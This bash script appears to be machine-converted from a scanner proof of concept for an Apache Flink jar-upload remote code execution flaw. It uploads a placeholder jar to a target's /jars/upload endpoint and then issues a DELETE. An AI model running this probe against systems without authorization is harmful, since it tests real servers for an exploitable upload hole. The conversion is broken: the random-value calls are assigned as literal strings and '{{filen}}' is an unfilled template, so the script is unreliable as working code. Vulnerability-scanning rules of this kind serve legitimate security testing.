#!/bin/bash
# Converted from pocs\apache-flink-upload-rce.yml

r1="randomLowercase(8)"
r2="randomLowercase(4)"

echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/jars"

echo "Using ./bin/httpie.exe to run rule r1..."
./bin/httpie.exe POST "$1/jars/upload" "Content-Type:multipart/form-data;boundary=8ce4b16b22b58894aa86c421e8759df3" "--8ce4b16b22b58894aa86c421e8759df3
Content-Disposition: form-data; name=\"jarfile\";filename=\"$r2.jar\"
Content-Type:application/octet-stream

$r1
--8ce4b16b22b58894aa86c421e8759df3--
"

echo "Using ./bin/httpie.exe to run rule r2..."
./bin/httpie.exe DELETE "$1/jars/{{filen}}"
